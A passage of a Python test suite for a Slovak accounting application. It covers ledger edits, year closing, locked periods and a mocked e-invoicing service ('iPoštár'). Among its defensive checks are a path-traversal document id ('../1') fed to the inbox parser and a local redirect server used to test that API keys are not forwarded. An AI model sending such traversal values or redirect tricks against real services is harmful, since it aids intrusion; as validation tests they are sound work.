    fv = C.post(u + "/invoices", json={"kind": "FV", "partner": {"name": "Beta a.s.", "street": "H", "city": "N"}, "date_issue": "2026-07-02", "lines": [{"text": "x", "qty": 1, "price": 100, "vat_code": "V23"}], "post": True}).json()
    row = next(e for e in fv["entries"] if e["d"] == "602"); p = lambda b: C.patch(u + f"/entries/{row['id']}", json=b)
    for bad in ({"vat_code": "V5"}, {"vat_code": ""}, {"vat_part": "D"}, {"date": "2026-08-01"}, {"partner": "Alfa"}, {"partner": ""}, {"ref": "1"}, {"currency": "USD", "fc_amount": 5}, {"md": "378"}, {"d": "343"}, {"vat_period": "2026-08"}):
        r = p(bad); assert r.status_code == 400 and fv["number"] in r.json()["detail"], (bad, r.text)
    for good in ({"d": "604"}, {"text": "iný text"}, {"center": "S1"}, {"partner": "Beta a.s."}, {"date": "2026-07-02"}, {"md": "311"}):
        assert p(good).status_code == 200, good
    r = C.post(u + "/entries", json={"date": "2026-07-05", "md": "311", "d": "602", "amount": 50, "doc_number": fv["number"]}); assert r.status_code == 400 and "nepridáva" in r.json()["detail"]
    assert C.post(u + f"/documents/{fv['id']}/unpost").status_code == 200 and p({"d": "602"}).status_code == 200


def test_bk16_exchange_difference_per_partner():
    """dvaja dodávatelia s tým istým číslom faktúry v cudzej mene sa v kurzovom rozdiele nemiešajú."""
    u = _bk("Kurzy BK", "90000009")
    for d, r in (("2026-08-19", 1.25), ("2026-08-31", 1.0)):
        C.post("/api/v1/fx/rates", json={"date": d, "currency": "CHF", "rate": r})
    _bk_fp(u, "1001", 1000, "One Inc", "N0", "2026-08-03", currency="CHF", fx_rate=1.25); _bk_fp(u, "1001", 3000, "Two Inc", "N0", "2026-08-03", currency="CHF", fx_rate=1.0)
    e = C.post(u + "/entries", json={"date": "2026-08-20", "md": "321", "d": "221", "partner": "One Inc", "ref": "1001", "currency": "CHF", "fc_amount": 1000, "fx_rate": 1.25}).json()
    assert [(x["md"], x["d"]) for x in C.get(u + f"/documents/{e['doc_id']}").json()["entries"]] == [("321", "221")] and _bk_open(u, "321") == {("321", "Two Inc", "1001"): -3000}
    from app import fx
    pos = fx.open_positions(int(u.rsplit("/", 1)[1]), "2026-08-31"); assert [(p["partner"], p["open_fc"], p["open_eur"]) for p in pos if p["account"] == "321"] == [("Two Inc", 3000, 3000)]
    assert _bk_fp(u, "1002", currency="CHF", fx_rate=-1.1).status_code == 400


def test_bk20_opening_document_of_the_closing_keeps_its_date():
    """hlavička dokladu uzávierky sa nemení; uzávierka sa dá zrušiť aj vtedy, keď bol dátum posunutý staršou verziou."""
    from app import db
    u = _bk("Uzávierka BK", "90000010")
    C.post(u + "/documents", json={"kind": "PS", "date_issue": "2026-01-01", "post": True, "entries": [{"md": "221", "d": "701", "amount": 9000}, {"md": "701", "d": "411", "amount": 9000}]})
    assert C.post(u + "/year-close?year=2026").status_code == 200
    ps = next(d for d in C.get(u + "/documents?all=1&kind=PS").json() if d["date_issue"] == "2027-01-01")
    r = C.patch(u + f"/documents/{ps['id']}", json={"date_issue": "2027-01-02", "date_tax": "2027-01-02"}); assert r.status_code == 400 and "uzávierky" in r.json()["detail"]
    db.run("UPDATE documents SET date_issue='2027-01-02', date_tax='2027-01-02' WHERE id=?", (ps["id"],)); db.commit()
    assert C.delete(u + "/year-close?year=2026").json()["deleted_documents"] == 2 and C.post(u + "/year-close?year=2026").status_code == 200


def test_bk21_quantity_zero_is_refused():
    """množstvo 0 nie je 1; prázdne množstvo ostáva 1."""
    u = _bk("Množstvo BK", "90000011")
    f = lambda qty: C.post(u + "/invoices", json={"kind": "FV", "partner": {"name": "Beta a.s."}, "date_issue": "2026-07-02", "lines": [{"text": "x", "price": 10, "vat_code": "V23", **qty}]})
    r = f({"qty": 0}); assert r.status_code == 400 and "množstvo" in r.json()["detail"]
    assert f({"qty": "0"}).status_code == 400 and f({}).json()["total"] == 12.3 and f({"qty": ""}).json()["total"] == 12.3 and f({"qty": -1}).json()["total"] == -12.3


def test_bk17_locked_period_partner_and_vs_until_the_year_is_closed():
    """V zamknutom období sa partner a VS menia do uzavretia roka, potom nie; mena nikdy."""
    u = _bk("Zámok BK", "90000012", vat_payer=0, ic_dph=None)
    C.post(u + "/documents", json={"kind": "PS", "date_issue": "2026-01-01", "post": True, "entries": [{"md": "221", "d": "701", "amount": 9000}, {"md": "701", "d": "411", "amount": 9000}]})
    f = _bk_fp(u, "1", code=None).json(); e = f["entries"][0]["id"]; C.patch(u, json={"locked_until": "2026-05-31"})
    p = lambda b: C.patch(u + f"/entries/{e}", json=b); h = lambda b: C.patch(u + f"/documents/{f['id']}", json=b)
    assert p({"ref": "5"}).status_code == 200 and p({"partner": "Delta"}).status_code == 200 and p({"partner": "Alfa s.r.o.", "ref": "1"}).status_code == 200
    assert h({"vs": "15"}).status_code == 200 and h({"partner": "Gama"}).status_code == 200 and C.get(u + f"/documents/{f['id']}").json()["entries"][0]["ref"] == "15"
    for b in ({"currency": "USD", "fc_amount": 55}, {"fx_rate": 2}, {"fc_amount": 3}):
        r = p(b); assert r.status_code == 400 and "mena" in r.json()["detail"] and "do uzavretia roka" in r.json()["detail"], r.text
    assert "zamknuté" in p({"amount": 5}).json()["detail"] and h({"ext_number": "9"}).status_code == 400 and h({"date_tax": "2026-06-05"}).status_code == 400
    assert C.post(u + "/year-close?year=2026").status_code == 200, C.get(u + "/year-close/checks?year=2026").text
    for r in (p({"ref": "6"}), p({"partner": "Delta"}), h({"vs": "16"}), h({"partner": "Delta"})):
        assert r.status_code == 400 and "Rok je uzavretý" in r.json()["detail"], r.text
    assert "mena" in p({"currency": "USD", "fc_amount": 55}).json()["detail"] and h({"text": "iný"}).status_code == 200
    assert C.delete(u + "/year-close?year=2026").status_code == 200 and p({"ref": "6"}).status_code == 200


def test_bk8_delivery_before_the_first_year_is_booked_in_it():
    """Faktúra s dodaním pred prvým rokom v programe sa účtuje v prvom roku k dňu, ktorý zvolí účtovník."""
    from app import db
    u = _bk("Prevzatá BK", "90000013", year=2027)
    ps = {"kind": "PS", "date_issue": "2027-01-01", "post": True, "entries": [{"md": "221", "d": "701", "amount": 1000}, {"md": "701", "d": "411", "amount": 1000}]}
    assert C.post(u + "/documents", json=ps).status_code == 200 and C.get(u + "/lookups").json()["company"]["books_from"] == "2027-01-01"
    fp = lambda ext, **k: C.post(u + "/documents", json={"kind": "FP", "partner": "Alfa", "ext_number": ext, "date_issue": "2027-01-08", "date_tax": "2026-12-28", "post": True,
                                                         "lines": [{"account": "518", "base": 100, "vat_code": "N23"}], **k})
    tb = lambda: {r["account"]: r["ks"] for r in C.get(u + "/reports/trial-balance?date_from=2027-01-01&date_to=2027-12-31").json()["rows"]}
    vat = lambda per: C.get(u + f"/vat/{per}").json()["dph"]["rows"]["r21"]
    q = fp("1").json(); assert "08.01.2027" in q["needs_confirm"] and "12/2026" in q["needs_confirm"] and "518" not in tb()
    d = fp("1", book_date="2027-01-15", vat_period="01/2027").json()
    assert d["status"] == "posted" and d["date_tax"] == "2026-12-28" and {(e["date"], e["vat_period"]) for e in d["entries"]} == {("2027-01-15", "2027-01")}
    assert (tb()["518"], tb()["321"]) == (100, -123) and _bk_open(u, "321") == {("321", "Alfa", "1"): -123} and vat("2027-01") == 23
    assert "28.12.2026" in d["prior"]["text"] and "2027" in d["prior"]["text"] and "01/2027" in d["prior"]["tax"] and not d["prior"]["stale"]
    assert fp("2", book_date="2026-12-30").status_code == 400 and fp("2", book_date="2027-01-15", vat_period="11/2026").status_code == 400
    # návrh: hromadne sa neschváli, v hlavičke sa zvolí dátum a obdobie, schválenie sa už nepýta; obdobie starého programu je voľba účtovníka
    n = fp("3", post=False).json(); assert {(e["date"], e["vat_period"]) for e in n["entries"]} == {("2027-01-08", None)}
    b = C.post(u + "/documents-bulk/post", json={"ids": [n["id"]]}).json(); assert b["posted"] == [] and "prvým rokom" in b["skipped"][0]["reason"]
    assert "needs_confirm" in C.post(u + f"/documents/{n['id']}/post").json()
    h = lambda b: C.patch(u + f"/documents/{n['id']}", json=b)
    r = h({"book_date": "2027-02-01", "vat_period": "12/2026"}).json(); assert {(e["date"], e["vat_period"]) for e in r["entries"]} == {("2027-02-01", "2026-12")} and "nepodáva" in r["prior"]["tax"]
    assert C.post(u + f"/documents/{n['id']}/post").json()["status"] == "posted" and vat("2027-02") == 0
    r = h({"vat_period": "2027-02"}).json(); assert vat("2027-02") == 23 and r["changed"] == ["book"]
    r = h({"date_tax": "2027-01-08"}).json(); assert r["prior"] is None and {(e["date"], e["vat_period"]) for e in r["entries"]} == {("2027-01-08", None)}      # dodanie v prvom roku: bežný doklad
    # vystavená faktúra: bez voľby sa nezaúčtuje, s voľbou je v roku 2027
    fv = {"kind": "FV", "partner": {"name": "Beta", "street": "a", "city": "b"}, "date_issue": "2027-01-04", "date_tax": "2026-12-30", "lines": [{"text": "x", "qty": 1, "price": 50, "vat_code": "V23"}], "post": True}
    r = C.post(u + "/invoices", json=fv); assert r.status_code == 400 and "zvoľ dátum účtovania" in r.json()["detail"]
    r = C.post(u + "/invoices", json={**fv, "book_date": "2027-01-04", "vat_period": "2026-12"}).json(); assert {(e["date"], e["vat_period"]) for e in r["entries"]} == {("2027-01-04", "2026-12")} and tb()["602"] == -50
    w = C.post(u + "/invoices", json={**fv, "post": False}).json(); assert C.post(u + f"/documents/{w['id']}/post", json={"force": True}).json()["entries"][0]["date"] == "2027-01-04"
    # riadok denníka a interný doklad pred prvým rokom: odmietnu sa s vysvetlením; staršie zápisy ukáže kontrola obdobia
    e = {"date": "2026-12-28", "md": "518", "d": "221", "amount": 5}
    r = C.post(u + "/entries", json=e); assert r.status_code == 400 and "prvým účtovným rokom" in r.json()["detail"]
    old = C.post(u + "/entries", json={**e, "other_year": True}).json(); assert old["date"] == "2026-12-28" and C.delete(u + f"/entries/{old['id']}").status_code == 200      # s výslovným potvrdením áno
    assert C.post(u + "/documents", json={"kind": "ID", "date_issue": "2026-12-28", "post": True, "entries": [{**e}]}).status_code == 400
    x = C.post(u + "/entries", json={**e, "date": "2027-01-02"}).json(); assert C.patch(u + f"/entries/{x['id']}", json={"date": "2026-12-28"}).status_code == 400
    # faktúra zaúčtovaná pred zápisom počiatočných stavov: kontrola ju nájde a hlavička opraví
    db.run("UPDATE entries SET date='2026-12-28', vat_period=NULL WHERE doc_id=?", (d["id"],)); db.commit()
    ck = {c["code"]: c for c in C.get(u + "/checks/2027-01").json()["checks"]}; assert ck["before_books"]["level"] == "err" and ck["before_books"]["count"] == 2 and C.get(u + f"/documents/{d['id']}").json()["prior"]["stale"]
    r = C.patch(u + f"/documents/{d['id']}", json={"book_date": "2027-01-20"}).json(); assert {e["date"] for e in r["entries"]} == {"2027-01-20"} and tb()["518"] == 205
    # firma, ktorá v programe vedie aj predošlý rok, sa správa ako doteraz
    o = _bk("Vedie dva roky BK", "90000015", year=2026); _bk_fp(o, "1", date="2026-03-01"); C.patch(o, json={"year": 2027})
    d2 = C.post(o + "/documents", json={"kind": "FP", "partner": "Alfa", "ext_number": "9", "date_issue": "2027-01-08", "date_tax": "2026-12-28", "post": True, "lines": [{"account": "518", "base": 1, "vat_code": "N23"}]}).json()
    assert d2["prior"] is None and d2["entries"][0]["date"] == "2026-12-28"


# ---- iPoštár a registre: spoločná napodobenina služby
class _Postar:
    """Napodobená služba iPoštár: hook(method, path, params, data) smie odpovedať sám trojicou (stav, hlavičky, telo), inak platí dokumentácia."""
    KEY = "ipk_audit_kluc_1234"

    def __init__(self, sandbox=False):
        self.sandbox, self.hook, self.box, self.sent, self.calls, self.status = sandbox, None, {}, {}, [], "SENT"

    @staticmethod
    def j(status, obj, **headers):
        return status, {"Content-Type": "application/json", **headers}, json.dumps(obj).encode()

    def __call__(self, l, method, path, params=None, data=None, headers=None):
        import re
        self.calls.append((method, path, dict(params or {}), dict(headers or {}), data))
        r = self.hook and self.hook(method, path, dict(params or {}), data)
        if r:
            return r
        if path == "/account":
            return self.j(200, {"name": "Účet s. r. o.", "sandbox": self.sandbox})
        if path.startswith("/participants/"):
            return self.j(200, {"registered": True, "receivesInvoices": True, "name": "Príjemca"})
        if method == "POST":
            ref = re.search(rb"<cbc:ID>([^<]+)</cbc:ID>", data).group(1).decode()
            if ref in self.sent:
                return self.j(409, {"error": "DUPLICATE_INVOICE_REF", "id": self.sent[ref]})
            self.sent[ref] = 7000 + len(self.sent)
            return self.j(202, {"id": self.sent[ref], "status": "QUEUED", "invoiceRef": ref, "sandbox": self.sandbox})
        if path.startswith("/invoices/"):
            return self.j(200, {"status": self.status, "error": None, "mls_status": None, "sandbox": self.sandbox})
        if path == "/inbox":
            return self.j(200, {"documents": [{"id": k} for k in self.box], "hasMore": False, "nextCursor": None})
        k = path.split("/")[2]
        return (200, {"Content-Type": "application/xml"}, self.box[k]) if k in self.box else self.j(404, {"error": "NOT_FOUND"})

    posts = property(lambda self: [c for c in self.calls if c[0] == "POST"])


def _postar_firm(name, **kw):
    """Firma s kľúčom iPoštár, partnerom a funkciou na novú faktúru."""
    c = C.post("/api/v1/companies", json={"name": name, "year": 2026, "vat_payer": 1, "dic": "2021000001", "ic_dph": "SK2021000001", "ico": "51000001", "iban": "SK3112000000198742637541", **kw}).json()["id"]
    u = f"/api/v1/c/{c}"
    P = {"name": "Odberateľ siete, a. s.", "ico": "36123456", "dic": "2020123456", "ic_dph": "SK2020123456", "street": "Dlhá 1", "city": "Nitra", "zip": "94901", "country": "SK"}
    def fv(post=True, cl=None, **k):
        r = (cl or C).post(u + "/invoices", json={"kind": "FV", "partner": P, "date_issue": "2026-12-10", "date_tax": "2026-12-10", "post": post,
                                                  "lines": [{"text": "Služba", "qty": 1, "unit": "ks", "price": 100, "vat_code": "V23", "account": "602"}], **k})
        assert r.status_code == 200, r.text
        return r.json()
    return c, u, fv


def _postar_clean():
    from app import db
    for t in ("ipostar_links", "ipostar_seen", "ipostar_sent"):
        db.run(f"DELETE FROM {t}")
    db.commit()


def _with_users(roles):
    """Zapne prihlasovanie: (správca, {rola: klient}) pre firmu; na konci treba _no_users()."""
    C.post("/api/v1/users", json={"login": "spravca", "name": "Správca", "password": "dlhe-heslo-1"})
    admin, out = client(), {}
    assert admin.post("/api/v1/login", json={"login": "spravca", "password": "dlhe-heslo-1"}).status_code == 200
    for role, cid in roles.items():
        uid = admin.post("/api/v1/users", json={"login": "u-" + role, "name": role, "password": "heslo-dlhe-123"}).json()["id"]
        assert admin.put(f"/api/v1/users/{uid}/companies/{cid}", json={"role": role}).status_code == 200
        out[role] = client()
        assert out[role].post("/api/v1/login", json={"login": "u-" + role, "password": "heslo-dlhe-123"}).status_code == 200
    return admin, out


def _no_users():
    from app import db
    for t in ("sessions", "user_company", "devices", "auth_tokens", "users"):
        db.run(f"DELETE FROM {t}")
    db.commit()


def test_ipostar_draft_is_never_sent_and_sent_invoice_is_locked(monkeypatch):
    """návrh s dočasným číslom ani faktúra vrátená do návrhu neodíde nikomu; odoslaná faktúra sa
    nemení, nevracia do návrhu ani nemaže; účtovník smie zmeniť len účty jej riadkov."""
    from app import ipostar as ip, db
    srv = _Postar(); monkeypatch.setattr(ip, "request", srv)
    c, u, fv = _postar_firm("Odosielateľ NI1 s. r. o.")
    try:
        assert C.put(u + "/ipostar", json={"api_key": srv.KEY}).status_code == 200
        d = fv(post=False)
        assert d["number"].startswith("NFV") and d["ipostar"]["draft"] is True
        admin, s = _with_users({"owner": c, "staff": c, "junior": c, "accountant": c})
        for who in (admin, *s.values()):
            r = who.post(u + f"/documents/{d['id']}/ipostar", json={})
            assert r.status_code == 400 and "nie je vystavená" in r.json()["detail"], r.text
            assert who.post(u + f"/documents/{d['id']}/ipostar", json={"check": True}).status_code == 400
        assert not srv.posts
        # klient vystaví faktúru: má číslo z radu a čaká na schválenie - odoslať ju smie
        k = fv(cl=s["owner"])
        assert k["status"] == "proposed" and not k["number"].startswith("NFV") and "draft" not in k["ipostar"]
        assert s["owner"].post(u + f"/documents/{k['id']}/ipostar", json={}).status_code == 200 and len(srv.posts) == 1
        # odoslaná faktúra: nikto ju nevráti do návrhu, nezmení ani nezmaže; účtovník zmení len účty riadkov
        acc = s["accountant"]; e = fv(cl=acc); eu = u + f"/documents/{e['id']}"
        assert acc.post(eu + "/ipostar", json={}).status_code == 200 and acc.get(eu).json()["ipostar"]["locked"] is True
        rev = next(x for x in e["entries"] if x["d"] == "602"); vat_ = next(x for x in e["entries"] if x["d"].startswith("343")); ent = u + f"/entries/{rev['id']}"
        body = {"kind": "FV", "partner_id": e["partner_id"], "date_issue": "2026-12-10", "date_tax": "2026-12-10", "post": True, "lines": [{"text": "Služba", "qty": 1, "price": 999, "vat_code": "V23"}]}
        for who in (admin, acc):
            for r in (who.post(eu + "/unpost"), who.put(u + f"/invoices/{e['id']}", json=body), who.delete(ent), who.patch(ent, json={"amount": 999}), who.patch(ent, json={"text": "iné"}),
                      who.patch(ent, json={"vat_code": "V19"}), who.patch(ent, json={"date": "2026-12-11"}), who.patch(ent, json={"md": "343"}), who.patch(u + f"/entries/{vat_['id']}", json={"d": "602"}),
                      who.post(u + "/entries", json={"doc_id": e["id"], "date": "2026-12-10", "text": "navyše", "md": "311", "d": "602", "amount": 1})):
                assert r.status_code == 409 and "dobropisom" in r.json()["detail"], r.text
        for who in ("owner", "staff", "junior"):
            assert s[who].put(u + f"/invoices/{e['id']}", json=body).status_code >= 400 and s[who].patch(ent, json={"d": "604"}).status_code == 403
            assert s[who].put(u + f"/invoices/{k['id']}", json=body).status_code >= 400 and s[who].delete(u + f"/documents/{k['id']}").status_code >= 400
        r = acc.patch(ent, json={"d": "604", "amount": 100})
        assert r.status_code == 200 and r.json()["d"] == "604" and r.json()["vat_code"] == "V23" and r.json()["amount"] == 100
        # klientom vystavená a odoslaná, ešte neschválená: účty v návrhu mení účtovník, nie junior; dá sa schváliť, nie zahodiť
        dr = next(x for x in acc.get(u + f"/documents/{k['id']}").json()["entries"] if x["d"] == "602")
        assert s["junior"].patch(u + f"/entries/{dr['id']}", json={"d": "604"}).status_code == 409 and acc.patch(u + f"/entries/{dr['id']}", json={"d": "604"}).status_code == 200
        assert acc.patch(u + f"/entries/{dr['id']}", json={"amount": 5}).status_code == 409 and acc.post(u + f"/documents/{k['id']}/propose").status_code == 409
        assert acc.delete(u + f"/documents/{k['id']}").status_code in (400, 409) and acc.post(u + f"/documents/{k['id']}/settle", json={"reason": "zahodiť"}).status_code == 409
        r = acc.post(u + f"/documents/{k['id']}/post").json()
        assert r["status"] == "posted" and r["ipostar"]["sent"]["remote_id"] == "7000" and r["total"] == 123
    finally:
        _no_users()
    # faktúra zapísaná riadkami (nie formulárom) má tú istú ochranu
    m = C.post(u + "/documents", json={"kind": "FV", "partner": "Odberateľ siete, a. s.", "date_issue": "2026-12-11", "date_tax": "2026-12-11", "ext_number": "R-1", "post": True,
                                       "lines": [{"account": "602", "base": 50, "vat_code": "V23"}]}).json()
    mu = u + f"/documents/{m['id']}"
    assert C.post(mu + "/ipostar", json={}).status_code == 200
    assert C.patch(u + f"/entries/{m['entries'][0]['id']}", json={"amount": 60}).status_code == 409 and C.post(mu + "/unpost").status_code == 409
    db.run("UPDATE ipostar_sent SET sandbox=1 WHERE doc_id=?", (m["id"],)); db.commit()                  # zásielka zo skúšobného účtu nikam neodišla
    assert C.post(mu + "/unpost").json()["status"] == "proposed" and C.post(mu + "/ipostar", json={}).status_code == 400       # vrátená do návrhu = nie je vystavená
    # neodoslaná (FAILED) sa smie opraviť
    f = fv(); C.post(u + f"/documents/{f['id']}/ipostar", json={}); srv.status = "FAILED"
    assert C.post(u + f"/documents/{f['id']}/ipostar/status").json()["sent"]["status"] == "FAILED"
    assert C.post(u + f"/documents/{f['id']}/unpost").json()["status"] == "proposed"
    _postar_clean()


def test_ipostar_conflict_unknown_answers_and_key_check(monkeypatch):
    """číslo, ktoré poštár už má, nie je dôkaz odoslania; odpoveď v neznámom tvare je chyba, nie "nič nové"
    ani overený kľúč; presmerovanie sa nenasleduje."""
    import http.server, threading
    from app import ipostar as ip, db
    srv = _Postar(); real = ip.request; monkeypatch.setattr(ip, "request", srv)
    a, ua, fva = _postar_firm("Prvá NI3 s. r. o."); b, ub, fvb = _postar_firm("Druhá NI3 s. r. o.", dic="2021000002", ic_dph="SK2021000002", ico="51000002")
    J = srv.j
    # kľúč sa uloží len pri zrozumiteľnej odpovedi; doterajší kľúč pri chybe ostáva
    html = (200, {"Content-Type": "text/html"}, b"<!doctype html><html>prihlasenie</html>")
    for ans, word in ((html, "HTML"), (J(200, [{"name": "X"}]), "zoznam"), (J(200, {"data": {"name": "X", "sandbox": False}}), "data"), (J(200, {"name": "X"}), "name"),
                      (J(200, {"name": "X", "sandbox": "false"}), "sandbox"), (J(200, {}), "prázdna"), ((200, {}, b""), "prázdna")):
        srv.hook = lambda *x, ans=ans: ans
        r = C.put(ua + "/ipostar", json={"api_key": srv.KEY})
        assert r.status_code == 502 and "nerozumie" in r.json()["detail"] and "sa neuložil" in r.json()["detail"] and word in r.json()["detail"], r.text
        assert C.get(ua + "/ipostar").json() == {"configured": False}
    srv.hook = None
    for u in (ua, ub):
        assert C.put(u + "/ipostar", json={"api_key": srv.KEY}).json()["sandbox"] is False
    # obe firmy majú faktúru s tým istým číslom na jednom účte poštára
    x, y = fva(), fvb()
    assert x["ext_number"] == y["ext_number"] and C.post(ua + f"/documents/{x['id']}/ipostar", json={}).status_code == 200
    r = C.post(ub + f"/documents/{y['id']}/ipostar", json={})
    assert r.status_code == 400 and "7000" in r.json()["detail"] and "neodoslaná" in r.json()["detail"], r.text
    assert C.get(ub + f"/documents/{y['id']}").json()["ipostar"]["sent"] is None
    assert [z["action"] for z in C.get(ub + "/audit").json()].count("send-unclear") == 1
    # odpoveď, ktorá vráti kľúč požiadavky, je táto faktúra (stratená odpoveď na prvé odoslanie)
    seen = []
    def echo(m, path, q, data):
        if m == "POST":
            seen.append(srv.calls[-1][3]["Idempotency-Key"]); return J(409, {"error": "DUPLICATE_INVOICE_REF", "id": 9, "idempotencyKey": seen[-1]})
    srv.hook = echo
    r = C.post(ub + f"/documents/{y['id']}/ipostar", json={}).json()
    assert r["duplicate"] is True and r["sent"]["remote_id"] == "9"
    # neistý výsledok sa povie a nič sa nezaznamená; ten istý súbor má ten istý kľúč požiadavky, opravený iný
    z = fvb()
    def lost(m, path, q, data):
        if m == "POST":
            seen.append(srv.calls[-1][3]["Idempotency-Key"]); raise ip.PostarError("Odpoveď iPoštár prišla neúplná - skús to znova", None, ip.NO_ANSWER)
    srv.hook = lost; seen.clear()
    for _ in range(2):
        r = C.post(ub + f"/documents/{z['id']}/ipostar", json={}); assert r.status_code == 502 and "Nie je isté" in r.json()["detail"]
    C.post(ub + f"/documents/{z['id']}/unpost")
    C.put(ub + f"/invoices/{z['id']}", json={"kind": "FV", "partner_id": z["partner_id"], "date_issue": "2026-12-10", "date_tax": "2026-12-10", "post": True, "lines": [{"text": "Služba", "qty": 1, "price": 55, "vat_code": "V23"}]})
    C.post(ub + f"/documents/{z['id']}/ipostar", json={})
    assert seen[0] == seen[1] != seen[2] and C.get(ub + f"/documents/{z['id']}").json()["ipostar"]["sent"] is None
    for ans in (html, J(202, {"status": "QUEUED"}), J(202, [1])):
        srv.hook = lambda m, *x, ans=ans: ans if m == "POST" else None
        r = C.post(ub + f"/documents/{z['id']}/ipostar", json={}); assert r.status_code == 502 and "nevrátil jej identifikátor" in r.json()["detail"]
    for ans in (html, J(200, {"data": {"registered": True}}), J(200, {"registered": "false"})):        # príjemca
        srv.hook = lambda m, *x, ans=ans: ans
        r = C.post(ub + f"/documents/{z['id']}/ipostar", json={}); assert r.status_code == 502 and "overenie príjemcu" in r.json()["detail"]
    # zoznam doručených
    D = [{"id": 1}, {"id": 2}]
    bad = (html, (200, {}, b"<documents/>"), (200, {}, b""), J(200, "ok"), J(200, {}), J(200, {"results": D}), J(200, {"data": {"documents": D}}), J(200, {"documents": [{"documentId": 1}]}), J(200, {"documents": ["1"]}),
           J(200, {"documents": [{"id": "../1"}]}), J(200, {"documents": D, "has_more": True, "next_cursor": "2"}), J(200, {"documents": D, "page": 1, "totalPages": 2}), J(200, {"documents": D, "hasMore": True}),
           J(200, {"documents": D, "hasMore": True, "nextCursor": "x"}), J(200, {"documents": D, "hasMore": False, "nextCursor": None, "total": 3}), J(200, {"documents": D, "pagination": {"hasMore": True, "nextCursor": "x"}}),
           J(200, {"documents": D, "nextCursor": "x"}), J(200, [{"id": i} for i in range(200)]), J(200, {"documents": D, "meta": {"total": 9}}))
    for ans in bad:
        srv.hook = lambda *x, ans=ans: ans
        r = C.get(ub + "/ipostar/inbox"); assert r.status_code == 502 and ("nerozumie" in r.json()["detail"] or "nedal prečítať celý" in r.json()["detail"]), (ans, r.text)
    good = (J(200, {"documents": D, "hasMore": False, "nextCursor": None}), J(200, {"items": D, "total": 2, "page": 1, "totalPages": 1, "limit": 200}), J(200, D), J(200, {"documents": D, "hasMore": False, "nextCursor": "x"}))
    for ans in good:
        srv.hook = lambda *x, ans=ans: ans
        assert C.get(ub + "/ipostar/inbox").json()["new"] == ["1", "2"], ans
    srv.hook = lambda m, path, q, data: J(200, {"documents": [{"id": 1}], "hasMore": True, "nextCursor": "b"}) if not q.get("cursor") else J(200, {"documents": [{"id": 2}], "hasMore": False, "nextCursor": None})
    assert C.get(ub + "/ipostar/inbox").json()["new"] == ["1", "2"]
    assert C.get(ub + "/ipostar").json()["last_pull"] is None
    # skutočné volanie, presmerovanie na iný server - kľúč tam nepríde; useknutá odpoveď nie je pád programu
    got = []
    class Other(http.server.BaseHTTPRequestHandler):
        def do_GET(self): got.append(dict(self.headers)); self.send_response(200); self.end_headers(); self.wfile.write(b'{"name": "cudzi", "sandbox": false}')
        do_POST = do_GET
        def log_message(self, *a): pass
    other = http.server.HTTPServer(("127.0.0.1", 0), Other); threading.Thread(target=other.serve_forever, daemon=True).start()
    class Redir(Other):
        def do_GET(self):
            if "/xml" in self.path:
                self.send_response(200); self.send_header("Content-Length", "900"); self.end_headers(); self.wfile.write(b"<Invoice"); return
            self.send_response(302); self.send_header("Location", f"http://localhost:{other.server_port}/account"); self.end_headers()
        do_POST = do_GET
    first = http.server.HTTPServer(("127.0.0.1", 0), Redir); threading.Thread(target=first.serve_forever, daemon=True).start()
    monkeypatch.setattr(ip, "request", real); monkeypatch.setenv("DENNIK_IPOSTAR_URL", f"http://127.0.0.1:{first.server_port}")
    try:
        r = C.put(ub + "/ipostar", json={"api_key": "ipk_iny_kluc_5678"})
        assert r.status_code == 400 and "presmeroval" in r.json()["detail"] and "localhost" in r.json()["detail"] and not got, r.text
        r = C.post(ub + "/ipostar/take/5").json()
        assert r["result"] == "failed" and "neúplná" in r["error"] and r["unreachable"] is True
    finally:
        first.shutdown(); other.shutdown(); _postar_clean()


def test_ipostar_pull_faults_shared_key_sandbox_and_near_duplicates(monkeypatch):
    """výpadok doklad neskryje, chybný nezastaví ostatné, okno zoznamu nepreskočí nerozhodnuté; skúšobný
    a ostrý účet majú vlastné záznamy; faktúra bez čísla odberateľa sa pri spoločnom kľúči nepreberá; možná duplicita sa označí."""
    from app import ipostar as ip, db
    srv = _Postar(sandbox=True); monkeypatch.setattr(ip, "request", srv)
    s, us, fv = _postar_firm("Dodávateľ NI6 s. r. o.", ico="51000006", dic="2021000006", ic_dph="SK2021000006")
    xml = lambda d: C.get(us + f"/documents/{d['id']}/peppol.xml").content
    x1, x2, x3, x4 = (xml(fv()) for _ in range(4))
    k = C.post("/api/v1/companies", json={"name": "Odberateľ siete, a. s.", "year": 2026, "vat_payer": 1, "ico": "36123456", "dic": "2020123456"}).json()["id"]; uk = f"/api/v1/c/{k}"
    C.put(uk + "/ipostar", json={"api_key": srv.KEY})
    take = lambda rid, u=uk: C.post(u + f"/ipostar/take/{rid}").json()
    new = lambda u=uk: C.get(u + "/ipostar/inbox").json()["new"]
    srv.box = {"1": x1, "2": x2, "3": x3, "4": b"<x>nie je faktura</x>"}
    # dočasný výpadok: HTML, useknutý súbor, obal JSON, 500, bez odpovede - vždy "failed", doklad ostáva v zozname a potom sa prevezme
    def down(*a): raise ip.PostarError("iPoštár je nedostupný: timed out", None, ip.NO_ANSWER)
    for ans in (lambda *a: (200, {}, b"<html><body>udrzba</body></html>"), lambda *a: (200, {}, x2[:900]), lambda *a: srv.j(200, {"xml": "..."}), lambda *a: srv.j(500, {"error": "INTERNAL"}), lambda *a: srv.j(404, {}), down):
        srv.hook = ans; r = take("2"); assert r["result"] == "failed" and r["id"] == "2" and r["error"], r
    srv.hook = lambda *a: srv.j(429, {"error": "RATE"}); assert C.post(uk + "/ipostar/take/2").status_code == 400       # obmedzenie účtu preberanie zastaví
    srv.hook = None
    assert take("1")["result"] == "imported" and new() == ["2", "3", "4"]
    # okno zoznamu: posunie sa až po úplnom preberaní, nie po prvom prevzatom doklade
    since = C.get(uk + "/ipostar/inbox").json()["since"]
    assert (__import__("datetime").date.today() - __import__("datetime").date.fromisoformat(since)).days == 120 and C.get(uk + "/ipostar").json()["last_pull"]
    assert take("2")["result"] == "imported" and take("3")["result"] == "imported"
    r = take("4"); assert r["result"] == "unreadable" and r["number"]                                      # celé XML, ale nie faktúra: čaká v schránke so súborom
    d = C.get(uk + f"/documents/{r['id']}").json(); assert d["status"] == "inbox" and d["file_name"] == "ipostar-4.xml" and "nie je faktúra" in d["ai_note"]
    q = C.get(uk + "/ipostar/inbox").json(); assert q["new"] == [] and C.post(uk + "/ipostar/pulled", json={"listed": "2099-01-01"}).json() == {"ok": True}
    q = C.get(uk + "/ipostar/inbox").json(); assert (__import__("datetime").date.today() - __import__("datetime").date.fromisoformat(q["since"])).days == 14
    # UTF-16 a dlhá poznámka pred koreňom sú stále faktúra
